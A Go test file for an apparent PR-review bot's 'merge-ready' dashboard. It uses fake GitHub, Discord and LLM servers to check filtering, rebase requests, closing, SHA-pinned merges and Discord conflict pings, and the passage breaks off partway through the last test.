package web

import (
	"context"
	"crypto/ed25519"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/eidonix-ai/autobot/internal/discord"
	"github.com/eidonix-ai/autobot/internal/github"
	"github.com/eidonix-ai/autobot/internal/protocol"
	"github.com/eidonix-ai/autobot/internal/store"
	"github.com/eidonix-ai/autobot/internal/workflow"
)

type mergeCall struct {
	Name   string
	Number int
	SHA    string
	Method string
}

type postedGHComment struct {
	num  int
	body string
}

type recordingMergeGH struct {
	fakeGitHub
	mu             sync.Mutex
	calls          []mergeCall
	closed         []int
	closeErr       error
	gates          map[int]*github.PRGate
	listed         []github.Listed
	conflicts      []github.OpenPRConflict
	postedComments []postedGHComment
}

func (g *recordingMergeGH) Comment(_ context.Context, token, name string, n int, body string) (int64, string, error) {
	g.mu.Lock()
	g.postedComments = append(g.postedComments, postedGHComment{num: n, body: body})
	g.mu.Unlock()
	return g.fakeGitHub.Comment(context.Background(), token, name, n, body)
}

func (g *recordingMergeGH) OpenPRConflicts(_ context.Context, _, _ string) ([]github.OpenPRConflict, error) {
	g.mu.Lock()
	defer g.mu.Unlock()
	out := make([]github.OpenPRConflict, len(g.conflicts))
	copy(out, g.conflicts)
	return out, nil
}

func (g *recordingMergeGH) PullRequest(ctx context.Context, token, repo string, number int) (*github.PullRequest, error) {
	g.mu.Lock()
	for _, c := range g.conflicts {
		if c.Number == number {
			g.mu.Unlock()
			return &github.PullRequest{
				Number: c.Number, Title: c.Title, Body: c.Body, Author: c.Author,
				State: "open", Draft: c.Draft, HeadSHA: c.HeadSHA, Base: c.BaseRef,
				URL: fmt.Sprintf("https://github.com/%s/pull/%d", repo, c.Number),
			}, nil
		}
	}
	g.mu.Unlock()
	return g.fakeGitHub.PullRequest(ctx, token, repo, number)
}

func (g *recordingMergeGH) ListPulls(_ context.Context, _, _ string, _ string, _ int) ([]github.Listed, error) {
	g.mu.Lock()
	defer g.mu.Unlock()
	out := make([]github.Listed, len(g.listed))
	copy(out, g.listed)
	return out, nil
}

func (g *recordingMergeGH) MergePullRequest(_ context.Context, _, name string, number int, sha, method string) (string, error) {
	g.mu.Lock()
	g.calls = append(g.calls, mergeCall{Name: name, Number: number, SHA: sha, Method: method})
	g.mu.Unlock()
	if sha != "" {
		return sha, nil
	}
	return "mergedsha9999", nil
}

func (g *recordingMergeGH) ClosePullRequest(_ context.Context, _, _ string, number int) error {
	g.mu.Lock()
	err := g.closeErr
	if err == nil {
		g.closed = append(g.closed, number)
	}
	g.mu.Unlock()
	return err
}

func (g *recordingMergeGH) PRMergeGate(_ context.Context, _, _ string, number int, _ string) (*github.PRGate, error) {
	g.mu.Lock()
	defer g.mu.Unlock()
	if g.gates != nil {
		if gate, ok := g.gates[number]; ok {
			return gate, nil
		}
	}
	ok := true
	return &github.PRGate{Mergeable: &ok, MergeableState: "clean", CIState: "passed"}, nil
}

func (g *recordingMergeGH) snapshot() []mergeCall {
	g.mu.Lock()
	defer g.mu.Unlock()
	out := make([]mergeCall, len(g.calls))
	copy(out, g.calls)
	return out
}

func (g *recordingMergeGH) closedSnapshot() []int {
	g.mu.Lock()
	defer g.mu.Unlock()
	out := make([]int, len(g.closed))
	copy(out, g.closed)
	return out
}

// seedPRReview creates a realistic open PR, case_values, completed workflow run, and agent runs
// (lens + final review) so both /merge-ready and notifyMergeReady can exercise real DB rows.
func seedPRReview(t *testing.T, e *env, ws *store.Workspace, num int, opts struct {
	title       string
	author      string
	association string
	headSHA     string
	reviewedSHA string
	draft       bool
	labels      []string
	explore     string
	summary     string
	risk        string
	riskConf    string
	valueProp   string
	finalModel  string
	lensModel   string
	superModel  string
}) (*store.Case, int64, workflow.Graph) {
	t.Helper()
	now := time.Now().UTC().Truncate(time.Second)
	lbls := opts.labels
	if len(lbls) == 0 {
		lbls = []string{"triage:ready"}
	}
	err := e.st.SaveItem(ws.ID, store.Item{
		Number:      num,
		Kind:        "pr",
		Title:       opts.title,
		State:       "open",
		Draft:       opts.draft,
		Author:      opts.author,
		Association: opts.association,
		Labels:      lbls,
		Created:     now.Add(-2 * time.Hour),
		Updated:     now,
	}, nil)
	if err != nil {
		t.Fatalf("SaveItem #%d: %v", num, err)
	}
	if err := e.st.SavePull(ws.ID, num, store.PullInfo{
		State:     "open",
		Draft:     opts.draft,
		Base:      "main",
		HeadRef:   "feat",
		HeadSHA:   opts.headSHA,
		Additions: 42,
		Deletions: 7,
		Updated:   now,
	}); err != nil {
		t.Fatalf("SavePull #%d: %v", num, err)
	}
	c, _, err := e.st.OpenCase(ws, num, "pr", opts.title, "PR opened")
	if err != nil {
		t.Fatalf("OpenCase #%d: %v", num, err)
	}
	if opts.explore != "" {
		_ = e.st.SetCaseValue(c.UUID, "explore.summary", opts.explore, "explore")
	}
	if opts.summary != "" {
		_ = e.st.SetCaseValue(c.UUID, "post_summary", opts.summary, "review")
	}
	if opts.risk != "" {
		_ = e.st.SetCaseValue(c.UUID, "merge_risk", opts.risk, "risk")
	}
	if opts.riskConf != "" {
		_ = e.st.SetCaseValue(c.UUID, "merge_risk.confidence", opts.riskConf, "risk")
	}
	if opts.valueProp != "" {
		_ = e.st.SetCaseValue(c.UUID, "value_proposition", opts.valueProp, "val")
	}

	// Build a minimal PR workflow with a Super Agent default and a completed Final review agent step.
	superRef := workflow.ModelRef{}
	if opts.superModel != "" {
		superRef = workflow.ModelRef{Provider: 0, Model: opts.superModel}
	}
	g := workflow.Graph{
		Defaults: workflow.ModelDefaults{Super: superRef},
		Nodes: []workflow.Node{
			{ID: "ev1", Type: "pr_opened", Name: "PR opened"},
			{ID: "esc1", Type: workflow.PRSuperReview, Name: "Deep review"},
			{ID: "lens1", Type: workflow.Agent, Name: "Correctness lens"},
			{ID: "final1", Type: workflow.Agent, Name: "Final review"},
		},
		Links: []workflow.Link{
			{From: "ev1", Out: "out", To: "lens1"},
			{From: "lens1", Out: "out", To: "final1"},
			{From: "esc1", Out: "out", To: "final1"},
		},
	}
	rawGraph, _ := json.Marshal(g)
	if opts.superModel != "" {
		wf, _ := e.st.Workflow(ws.ID, workflow.PR)
		base := 0
		if wf != nil {
			base = wf.Version
		}
		if _, err := e.st.SaveWorkflow(ws.ID, workflow.PR, base, string(rawGraph), nil); err != nil {
			t.Fatalf("SaveWorkflow: %v", err)
		}
	}
	runID, err := e.st.StartWorkflowRun(store.WorkflowRun{
		WorkspaceID: ws.ID,
		Kind:        workflow.PR,
		EventNode:   "ev1",
		Item:        num,
		HeadSHA:     opts.reviewedSHA,
		Graph:       string(rawGraph),
	}, []string{"ev1", "esc1", "lens1", "final1"}, nil)
	if err != nil {
		t.Fatalf("StartWorkflowRun: %v", err)
	}
	if opts.lensModel != "" {
		arLens, _, _, err := e.st.StartAgentRun(store.AgentRun{
			WorkspaceID: ws.ID,
			Kind:        workflow.PR,
			NodeID:      "lens1",
			NodeName:    "Correctness lens",
			Item:        num,
			Model:       opts.lensModel,
		}, nil)
		if err != nil {
			t.Fatalf("StartAgentRun lens: %v", err)
		}
		_ = e.st.SaveAgentRun(arLens, "met", "ok", 0)
		_ = e.st.SetWorkflowStep(runID, store.WorkflowStep{NodeID: "lens1", Status: "done", AgentRun: arLens, Output: "no issues"})
	}
	finalModel := opts.finalModel
	if finalModel == "" {
		finalModel = "deepseek-4.1-flash-1017"
	}
	arFinal, _, _, err := e.st.StartAgentRun(store.AgentRun{
		WorkspaceID: ws.ID,
		Kind:        workflow.PR,
		NodeID:      "final1",
		NodeName:    "Final review",
		Item:        num,
		Model:       finalModel,
	}, nil)
	if err != nil {
		t.Fatalf("StartAgentRun final: %v", err)
	}
	_ = e.st.SaveAgentRun(arFinal, "met", opts.summary, 0)
	_ = e.st.SetWorkflowStep(runID, store.WorkflowStep{NodeID: "ev1", Status: "done"})
	_ = e.st.SetWorkflowStep(runID, store.WorkflowStep{NodeID: "final1", Status: "done", AgentRun: arFinal, Output: opts.summary})
	_ = e.st.FinishWorkflowRun(runID, "done")
	return c, runID, g
}

type discordRequest struct {
	Method string
	Path   string
	Body   map[string]any
	Raw    string
}

type mockMergeDiscord struct {
	mu            sync.Mutex
	reqs          []discordRequest
	forbidDelete  bool
	activeThreads []map[string]any
	archThreads   []map[string]any
	textMessages  []map[string]any
	nextThreadNum int
	nextMsgNum    int
	srv           *httptest.Server
}

func startMockMergeDiscord(t *testing.T) *mockMergeDiscord {
	t.Helper()
	m := &mockMergeDiscord{}
	m.srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		rawBytes, _ := io.ReadAll(r.Body)
		raw := string(rawBytes)
		var parsed map[string]any
		_ = json.Unmarshal(rawBytes, &parsed)
		m.mu.Lock()
		m.reqs = append(m.reqs, discordRequest{Method: r.Method, Path: r.URL.Path, Body: parsed, Raw: raw})
		forbidDel := m.forbidDelete
		active := m.activeThreads
		arch := m.archThreads
		tmsgs := m.textMessages
		m.mu.Unlock()

		switch {
		case r.URL.Path == "/users/@me":
			io.WriteString(w, `{"id":"1","username":"flare-autobot"}`)
		case r.URL.Path == "/users/@me/guilds":
			io.WriteString(w, `[{"id":"g1","name":"Local Inference Lab"}]`)
		case r.Method == http.MethodGet && r.URL.Path == "/guilds/g1/channels":
			io.WriteString(w, `[{"id":"f-merge","name":"ready-to-merge","type":15},{"id":"t1","name":"general","type":0}]`)
		case r.Method == http.MethodGet && r.URL.Path == "/guilds/g1/members/search":
			q := strings.ToLower(r.URL.Query().Get("query"))
			if q == "jcartu_dc" {
				io.WriteString(w, `[{"nick":"","user":{"id":"u-jcartu-99","username":"jcartu_dc","global_name":"JCartu"}}]`)
			} else {
				io.WriteString(w, `[]`)
			}
		case r.Method == http.MethodGet && r.URL.Path == "/channels/f-merge":
			io.WriteString(w, `{"id":"f-merge","guild_id":"g1","name":"ready-to-merge","type":15,"available_tags":[{"id":"tag-r","name":"r"},{"id":"tag-r2","name":"r2"},{"id":"tag-ready","name":"ready-to-merge"},{"id":"tag-merged","name":"merged"},{"id":"tag-low","name":"low-risk"},{"id":"tag-high","name":"medium-high"},{"id":"tag-p1","name":"P1"},{"id":"tag-bug","name":"bug"}]}`)
		case r.Method == http.MethodGet && r.URL.Path == "/channels/t1":
			io.WriteString(w, `{"id":"t1","guild_id":"g1","name":"general","type":0}`)
		case r.Method == http.MethodGet && r.URL.Path == "/channels/t1/messages":
			if tmsgs == nil {
				tmsgs = []map[string]any{}
			}
			_ = json.NewEncoder(w).Encode(tmsgs)
		case r.Method == http.MethodGet && r.URL.Path == "/guilds/g1/threads/active":
			_ = json.NewEncoder(w).Encode(map[string]any{"threads": active})
		case r.Method == http.MethodGet && r.URL.Path == "/channels/f-merge/threads/archived/public":
			_ = json.NewEncoder(w).Encode(map[string]any{"threads": arch, "has_more": false})
		case r.Method == http.MethodPost && r.URL.Path == "/users/@me/channels":
			recipient, _ := parsed["recipient_id"].(string)
			fmt.Fprintf(w, `{"id":"dm-%s"}`, recipient)
		case r.Method == http.MethodPost && r.URL.Path == "/channels/f-merge/threads":
			m.mu.Lock()
			m.nextThreadNum++
			n := m.nextThreadNum
			m.mu.Unlock()
			fmt.Fprintf(w, `{"id":"th-mr-%d","message":{"id":"msg-mr-%d"}}`, n, n)
		case r.Method == http.MethodPost && strings.HasSuffix(r.URL.Path, "/messages/bulk-delete"):
			if forbidDel {
				w.WriteHeader(http.StatusForbidden)
				io.WriteString(w, `{"message":"Missing Permissions"}`)
				return
			}
			w.WriteHeader(http.StatusNoContent)
		case r.Method == http.MethodPost && strings.HasSuffix(r.URL.Path, "/messages"):
			m.mu.Lock()
			m.nextMsgNum++
			n := m.nextMsgNum
			m.mu.Unlock()
			chID := strings.TrimSuffix(strings.TrimPrefix(r.URL.Path, "/channels/"), "/messages")
			fmt.Fprintf(w, `{"id":"msg-txt-%d","channel_id":%q}`, n, chID)
		case r.Method == http.MethodDelete && strings.HasPrefix(r.URL.Path, "/channels/"):
			if forbidDel {
				w.WriteHeader(http.StatusForbidden)
				io.WriteString(w, `{"message":"Missing Permissions"}`)
				return
			}
			w.WriteHeader(http.StatusNoContent)
		case r.Method == http.MethodPatch:
			io.WriteString(w, `{}`)
		default:
			http.NotFound(w, r)
		}
	}))
	old := discord.API
	discord.API = m.srv.URL
	t.Cleanup(func() { discord.API = old; m.srv.Close() })
	return m
}

func (m *mockMergeDiscord) snapshot() []discordRequest {
	m.mu.Lock()
	defer m.mu.Unlock()
	out := make([]discordRequest, len(m.reqs))
	copy(out, m.reqs)
	return out
}

func TestMergeReadyDashboardAndActions(t *testing.T) {
	e := newEnv(t)
	gh := &recordingMergeGH{}
	e.ui.gh = gh

	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("o/r", derek, "flare-autobot", "tok-good")
	if err != nil {
		t.Fatal(err)
	}

	// PR #11: Ready to Merge, fresh, first-time contributor, priority:P1, bug, with explore motivation & <details> in summary.
	type prSeed = struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}
	c11, _, _ := seedPRReview(t, e, ws, 11, prSeed{
		title:       "Fix FP8 KV cache alignment",
		author:      "newdev",
		association: "FIRST_TIME_CONTRIBUTOR",
		headSHA:     "aaaa111122223333444455556666777788889999",
		reviewedSHA: "aaaa111122223333444455556666777788889999",
		labels:      []string{"priority:P1", "bug", "area:kernels"},
		explore:     "**Author:** newdev (charter contributor; 3 merged PRs)\n**Motivation:** Fixes misalignment in `fp8_kv` decode buffers on Blackwell.\n",
		summary:     "### Recommendation: Ready To Merge\n\nAligns FP8 KV cache buffers to 128-byte boundaries cleanly with unit tests.\n\n- **Blockers:** 0 · **Should fix:** 0 · **Subtract/Simplify:** 2 · **Nits:** 1\n\n<details>\n<summary><strong>Walkthrough</strong></summary>\n\n- `kv.cu:42`: rounds stride up to 128 bytes.\n\n</details>\n\n<details>\n<summary><strong>Merge Risk:</strong> Low · up to <code>aaaa111</code></summary>\n\n- Confined to experimental FP8 path.\n\n</details>\n",
		risk:        "medium_high",
		riskConf:    "95%",
		valueProp:   "## Value Proposition\n\nPrevents silent corruption on Blackwell FP8 decoding.",
		finalModel:  "deepseek-4.1-flash-1017",
		lensModel:   "deepseek-4.1-flash-1017",
		superModel:  "gemini-4-neon",
	})
	_ = e.st.SetCaseValue(c11.UUID, "merge_ready:forum_post", "th-mr-1:msg-mr-1", "merge_ready")
	_ = e.st.SetCaseValue(c11.UUID, "final_review.report", "### Recommendation: Ready To Merge\n\n## Should Fix\nNone.\n\n## Nits\n- Rename `align_fp8` helper for clarity.\n", "review")
	_ = e.st.SetCaseValue(c11.UUID, "test_engineer.report", "All 14 FP8 unit tests passed on B200.", "test")
	_ = e.st.SaveFiles(ws.ID, 11, []store.ItemFile{
		{Path: "helios/src/fp8_cache.rs", Status: "modified", Additions: 30, Deletions: 5},
		{Path: "tests/test_fp8_cache.py", Status: "added", Additions: 12, Deletions: 2},
	})

	// PR #12: Ready to Merge, stale (new commits pushed since review) — MUST NOT appear in default Ready tab!
	seedPRReview(t, e, ws, 12, prSeed{
		title:       "Update Triton kernel launch",
		author:      "coredev",
		association: "MEMBER",
		headSHA:     "bbbb999900001111222233334444555566667777",
		reviewedSHA: "bbbb111100001111222233334444555566667777",
		labels:      []string{"enhancement", "performance"},
		summary:     "### Recommendation: Ready To Merge\n\n- **Blockers:** 0 | **Should Fix:** 0 | **Nits:** 0\n\nReduces launch overhead by 8%.\n",
		risk:        "medium_high",
		riskConf:    "78%",
		finalModel:  "deepseek-4.1-flash-1017",
		superModel:  "gemini-4-neon",
	})

	// PR #13: Changes Requested (hidden under default show=ready, visible under show=changes).
	seedPRReview(t, e, ws, 13, prSeed{
		title:       "Experimental scheduler",
		author:      "bob",
		association: "CONTRIBUTOR",
		headSHA:     "cccc111122223333444455556666777788889999",
		reviewedSHA: "cccc111122223333444455556666777788889999",
		labels:      []string{"enhancement"},
		summary:     "### Recommendation: Changes Requested\n\n- **Blockers:** 2 | **Should Fix:** 1 | **Nits:** 0\n\nRace condition on queue shutdown.\n",
		risk:        "medium_high",
		finalModel:  "deepseek-4.1-flash-1017",
		superModel:  "gemini-4-neon",
	})

	// PR #14: Draft PR (must never appear on /merge-ready).
	seedPRReview(t, e, ws, 14, prSeed{
		title:       "WIP draft experiment",
		author:      "bob",
		association: "CONTRIBUTOR",
		headSHA:     "dddd1111",
		reviewedSHA: "dddd1111",
		draft:       true,
		summary:     "### Recommendation: Ready To Merge\n\nDraft only.\n",
		finalModel:  "deepseek-4.1-flash-1017",
		superModel:  "gemini-4-neon",
	})

	// PR #15: Fresh Ready To Merge per Autobot, BUT blocked on GitHub by merge conflicts + 2 workflows awaiting approval!
	conflict := false
	gh.gates = map[int]*github.PRGate{
		15: {
			Mergeable:           &conflict,
			MergeableState:      "dirty",
			MaintainerCanModify: true,
			CanPush:             false,
			CIState:             "awaiting_approval",
			AwaitingApproval:    2,
		},
	}
	seedPRReview(t, e, ws, 15, prSeed{
		title:       "Bound persisting L2 cache limit",
		author:      "ray",
		association: "CONTRIBUTOR",
		headSHA:     "eeee111122223333444455556666777788889999",
		reviewedSHA: "eeee111122223333444455556666777788889999",
		labels:      []string{"priority:P2", "performance"},
		summary:     "### Recommendation: Ready To Merge\n\n- **Blockers:** 0 | **Should Fix:** 0 | **Nits:** 0\n\nBounds L2 limit cleanly.\n",
		risk:        "low",
		finalModel:  "deepseek-4.1-flash-1017",
		superModel:  "gemini-4-neon",
	})

	// Seed a fake OpenAI LLM provider so Request Re-Work tests full Autobot LLM drafting end-to-end.
	var llmSeenPrompt string
	llmSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, _ := io.ReadAll(r.Body)
		llmSeenPrompt = string(raw)
		w.Header().Set("Content-Type", "application/json")
		io.WriteString(w, `{"choices":[{"message":{"role":"assistant","content":"Before merging, please address the following nit:\n\n- Rename `+"`align_fp8`"+` helper for clarity.\n\nPush an update once ready for re-review."}}]}`)
	}))
	t.Cleanup(llmSrv.Close)
	prov, err := e.st.CreateProvider(store.ProviderEdit{Name: "LLM", Kind: store.KindOpenAI, Endpoint: llmSrv.URL + "/v1", Key: "k"}, derek)
	if err != nil {
		t.Fatal(err)
	}
	if err := e.st.SetProviderModels(prov.ID, []string{"deepseek-4.1-flash-1017", "gemini-4-neon"}); err != nil {
		t.Fatal(err)
	}
	if err := e.st.LendProvider(prov, []int64{ws.ID}, derek); err != nil {
		t.Fatal(err)
	}

	c := e.signIn("derek")
	code, body := c.get("/merge-ready")
	if code != http.StatusOK {
		t.Fatalf("GET /merge-ready: %d", code)
	}
	for _, want := range []string{
		"Fix FP8 KV cache alignment",
		"First-time contributor",
		"Charter contributor · 3 merged PRs",
		"Fixes misalignment in fp8_kv decode buffers on Blackwell.",
		"deepseek-4.1-flash-1017 reviewed, ready to merge",
		"✓ Clean merge",
		"✓ CI Done",
		"Low",
		"P1",
		"bug",
		"area:kernels",
		"helios",
		"tests",
		"2 files touched",
		"sc-drawer-row",
		"Blockers: 0",
		"Should-fix: 0",
		"Simplify: 2",
		"Nits: 1",
		"Rename <code>align_fp8</code> helper for clarity.",
		"All 14 FP8 unit tests passed on B200.",
		"Frontier Review (gemini-4-neon)",
		"Request Re-Work",
		"/static/mergeready.js",
		`id="rework-dialog"`,
		"/w/o/r/cases/11/value-proposition",
		"Walkthrough",
		"<code>kv.cu:42</code>",
	} {
		if !strings.Contains(body, want) {
			t.Errorf("GET /merge-ready missing %q", want)
		}
	}
	// No test hardware is online in this workspace, so "Send to Test" MUST NOT appear on PR cards!
	if strings.Contains(body, "data-send-test-open") {
		t.Errorf("GET /merge-ready should hide Send to Test button when no suitable online hardware is present")
	}
	// Raw HTML <details> or raw markdown headings must NOT leak into rendered scorecard!
	if strings.Contains(body, "&lt;details&gt;") || strings.Contains(body, "### Recommendation:") {
		t.Errorf("GET /merge-ready leaked raw markdown or <details> tag")
	}
	// Stale PR #12 AND GitHub-blocked PR #15 MUST NOT appear in default Ready to merge view!
	if strings.Contains(body, "Update Triton kernel launch") {
		t.Errorf("default show=ready must exclude stale PR #12 with newer commits")
	}
	if strings.Contains(body, "Bound persisting L2 cache limit") {
		t.Errorf("default show=ready must exclude GitHub-blocked PR #15 (conflicts / awaiting CI approval)")
	}
	if strings.Contains(body, "Experimental scheduler") {
		t.Errorf("default show=ready should not include Changes Requested PR #13")
	}
	if strings.Contains(body, "WIP draft experiment") {
		t.Errorf("/merge-ready should never include Draft PR #14")
	}

	// Clean PR #11 MUST NOT show rebase or resolve-conflict actions!
	if strings.Contains(body, "Ask Author to Rebase") || strings.Contains(body, "Resolve Merge Conflict") {
		t.Errorf("clean PR #11 should not show merge-conflict actions")
	}
	// Conflicted PR #15 (even though CI is also awaiting approval) MUST land in show=blocked — never
	// show=awaiting_ci — and must NOT prompt "Approve CI on GitHub" while unmergeable!
	_, awaitBody := c.get("/merge-ready?show=awaiting_ci")
	if strings.Contains(awaitBody, "Bound persisting L2 cache limit") {
		t.Errorf("conflicted PR #15 must not appear in show=awaiting_ci (CI should not run while unmergeable)")
	}
	_, blockedBody := c.get("/merge-ready?show=blocked")
	for _, want := range []string{"Bound persisting L2 cache limit", "✗ Merge conflicts", "View on GitHub", "Ask Author to Rebase", "Resolve Merge Conflict", "does not have write permissions on this repo"} {
		if !strings.Contains(blockedBody, want) {
			t.Errorf("show=blocked missing %q", want)
		}
	}
	if strings.Contains(blockedBody, "Approve CI on GitHub") {
		t.Errorf("conflicted PR #15 must not offer Approve CI on GitHub")
	}
	if strings.Contains(blockedBody, "Fix FP8 KV cache alignment") {
		t.Errorf("show=blocked should not include clean PR #11")
	}

	// Clicking Ask Author to Rebase posts a rebase comment as Autobot and flips the status badge to "Rebase requested"!
	fakeComments = nil
	rCode, rLoc, _ := c.post("/w/o/r/merge-ready/15/rebase", url.Values{
		"csrf": {c.csrf()},
		"from": {"/merge-ready?show=blocked"},
	})
	if rCode != http.StatusSeeOther || !strings.Contains(rLoc, "notice=Asked+%40ray+to+rebase") {
		t.Fatalf("POST rebase: status=%d loc=%q", rCode, rLoc)
	}
	if len(fakeComments) != 1 || !strings.Contains(fakeComments[0], "@ray") || !strings.Contains(fakeComments[0], "rebase onto `main`") {
		t.Fatalf("unexpected rebase comments: %+v", fakeComments)
	}
	_, afterRebase := c.get("/merge-ready?show=blocked")
	if !strings.Contains(afterRebase, "Rebase requested") || !strings.Contains(afterRebase, "Rebase Requested") {
		t.Errorf("expected Rebase requested badge & disabled button after posting rebase request")
	}

	// Dedicated Value Proposition page renders cleanly as HTML.
	vpCode, vpBody := c.get("/w/o/r/cases/11/value-proposition")
	if vpCode != http.StatusOK || !strings.Contains(vpBody, "Prevents silent corruption on Blackwell FP8 decoding.") {
		t.Fatalf("GET value-proposition page: status=%d", vpCode)
	}

	// show=stale shows stale PR #12 only.
	_, staleBody := c.get("/merge-ready?show=stale")
	if !strings.Contains(staleBody, "Update Triton kernel launch") || strings.Contains(staleBody, "Fix FP8 KV cache alignment") {
		t.Errorf("show=stale filter mismatch")
	}

	// Click-to-filter by label works (bug matches #11, enhancement does not).
	_, bugBody := c.get("/merge-ready?label=bug")
	if !strings.Contains(bugBody, "Fix FP8 KV cache alignment") {
		t.Errorf("label=bug should include PR #11")
	}
	_, enhBody := c.get("/merge-ready?label=enhancement")
	if strings.Contains(enhBody, "Fix FP8 KV cache alignment") {
		t.Errorf("label=enhancement should exclude PR #11")
	}

	// show=changes shows PR #13 only.
	_, chBody := c.get("/w/o/r/merge-ready?show=changes")
	if !strings.Contains(chBody, "Experimental scheduler") || strings.Contains(chBody, "Fix FP8 KV cache alignment") {
		t.Errorf("show=changes filter mismatch")
	}

	// Trigger steered Frontier Review on PR #11 and confirm steering is injected into the cloned workflow run!
	code, loc, _ := c.post("/w/o/r/merge-ready/11/super-review", url.Values{
		"csrf":     {c.csrf()},
		"steering": {"Check CUDA graph lifetime and memory aliasing."},
		"from":     {"/merge-ready"},
	})
	if code != http.StatusSeeOther || !strings.HasPrefix(loc, "/w/o/r/workflow-runs/") {
		t.Fatalf("POST super-review: status=%d loc=%q", code, loc)
	}
	var newRunID int64
	fmt.Sscanf(strings.TrimPrefix(loc, "/w/o/r/workflow-runs/"), "%d", &newRunID)
	newRun, rerr := e.st.WorkflowRun(newRunID)
	if rerr != nil {
		t.Fatalf("reading Frontier Review run #%d: %v", newRunID, rerr)
	}
	if !strings.Contains(newRun.Graph, "Check CUDA graph lifetime and memory aliasing.") || !strings.Contains(newRun.Note, "steering: Check CUDA graph lifetime") {
		t.Fatalf("steering missing from Frontier Review run #%d (note=%q)", newRunID, newRun.Note)
	}

	// Request Re-Work hits Autobot's LLM with the review report + short instruction and posts the drafted comment as Autobot!
	fakeComments = nil
	code, loc, _ = c.post("/w/o/r/merge-ready/11/rework", url.Values{
		"csrf": {c.csrf()},
		"note": {"Fix the nits"},
		"from": {"/merge-ready"},
	})
	if code != http.StatusSeeOther || !strings.Contains(loc, "notice=Autobot+drafted") {
		t.Fatalf("POST rework: status=%d loc=%q", code, loc)
	}
	if !strings.Contains(llmSeenPrompt, "Fix the nits") || !strings.Contains(llmSeenPrompt, "align_fp8") {
		t.Fatalf("LLM prompt missing instruction or review nit context: %s", llmSeenPrompt)
	}
	if len(fakeComments) != 1 || !strings.Contains(fakeComments[0], "Rename `align_fp8` helper for clarity") {
		t.Fatalf("unexpected rework comments: %+v", fakeComments)
	}

	// Close PR #12 without merging removes it from stale queue.
	code, loc, _ = c.post("/w/o/r/merge-ready/12/close", url.Values{
		"csrf": {c.csrf()},
		"from": {"/merge-ready?show=stale"},
	})
	if code != http.StatusSeeOther || !strings.Contains(loc, "notice=Closed") {
		t.Fatalf("POST close: status=%d loc=%q", code, loc)
	}
	if closed := gh.closedSnapshot(); len(closed) != 1 || closed[0] != 12 {
		t.Fatalf("expected ClosePullRequest(12), got %+v", closed)
	}
	_, afterClose := c.get("/merge-ready?show=stale")
	if strings.Contains(afterClose, "Update Triton kernel launch") {
		t.Errorf("closed PR #12 still appeared in stale view")
	}

	// Merge PR #11 from dashboard (SHA-pinned squash).
	code, loc, _ = c.post("/w/o/r/merge-ready/11/merge", url.Values{
		"csrf":   {c.csrf()},
		"sha":    {"aaaa111122223333444455556666777788889999"},
		"method": {"squash"},
		"from":   {"/merge-ready"},
	})
	if code != http.StatusSeeOther || !strings.Contains(loc, "notice=Merged") {
		t.Fatalf("POST merge: status=%d loc=%q", code, loc)
	}
	calls := gh.snapshot()
	if len(calls) != 1 || calls[0].Number != 11 || calls[0].Method != "squash" || calls[0].SHA != "aaaa111122223333444455556666777788889999" {
		t.Fatalf("unexpected MergePullRequest calls: %+v", calls)
	}
	// PR #11 should immediately vanish from /merge-ready.
	_, afterMerge := c.get("/merge-ready")
	if strings.Contains(afterMerge, "Fix FP8 KV cache alignment") {
		t.Errorf("merged PR #11 still appeared on /merge-ready")
	}
}

// TestDiscordChannelPostHerdingPing verifies that a Post block configured with
// Discord + DiscordChannel fires a simple channel message with {pr:author_discord}
// resolved to a real <@userID> mention, allowed_mentions.parse=["users"], and never
// auto-opens a bogus case file.
func TestDiscordChannelPostHerdingPing(t *testing.T) {
	md := startMockMergeDiscord(t)
	e := newEnv(t)
	gh := &recordingMergeGH{}
	e.ui.gh = gh

	now := time.Date(2026, 12, 6, 12, 0, 0, 0, time.UTC)
	e.ui.nowFn = func() time.Time { return now }

	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("o/r", derek, "flare-autobot", "tok-good")
	if err != nil {
		t.Fatal(err)
	}
	pub, _, _ := ed25519.GenerateKey(nil)
	if err := e.st.SetDiscordBot(ws, "good-token", hex.EncodeToString(pub), derek); err != nil {
		t.Fatal(err)
	}

	raw := func(v any) json.RawMessage { b, _ := json.Marshal(v); return b }
	g := workflow.Graph{
		Nodes: []workflow.Node{
			{ID: "cf1", Type: workflow.PRConflict, Name: "Conflict Nudge", Settings: raw(workflow.EventSettings{
				ConflictAfterHours: 0, ConflictMaxPerSweep: 5,
			})},
			{ID: "dc1", Type: workflow.Post, Name: "Ping in #autobot", Settings: raw(workflow.PostSettings{
				Trial: false, Discord: true, DiscordChannel: "ch-autobot",
				Message: "{pr:author_discord} PR #{pr:number} has merge conflicts — please rebase!",
			})},
		},
		Links: []workflow.Link{{From: "cf1", Out: "out", To: "dc1", In: "in"}},
	}
	if _, err := e.st.SaveWorkflow(ws.ID, workflow.PR, 0, string(raw(g)), derek); err != nil {
		t.Fatal(err)
	}
	if err := e.st.SetWorkflowLive(ws.ID, workflow.PR, true, derek); err != nil {
		t.Fatal(err)
	}
	_ = e.st.SaveItem(ws.ID, store.Item{
		Number: 55, Kind: "pr", Title: "Refactor KV cache", State: "open", Author: "jcartu",
		Body: "Fixes cache layout.\nDiscord: jcartu_dc", HeadSHA: "dddd111122223333444455556666777788889999",
		Created: now, Updated: now,
	}, nil)
	gh.conflicts = []github.OpenPRConflict{
		{Number: 55, Title: "Refactor KV cache", Author: "jcartu", HeadSHA: "dddd111122223333444455556666777788889999", Mergeable: "CONFLICTING"},
	}

	e.ui.scanCanvasPRConflicts(t.Context(), ws)
	waitFor(t, "discord channel ping sent", func() bool {
		for _, r := range md.snapshot() {
			if r.Method == http.MethodPost && r.Path == "/channels/ch-autobot/messages" {
				return true
			}
		}
		return false
	})

	var found bool
	for _, r := range md.snapshot() {
		if r.Method == http.MethodPost && r.Path == "/channels/ch-autobot/messages" {
			found = true
			content, _ := r.Body["content"].(string)
			if !strings.Contains(content, "<@u-jcartu-99>") {
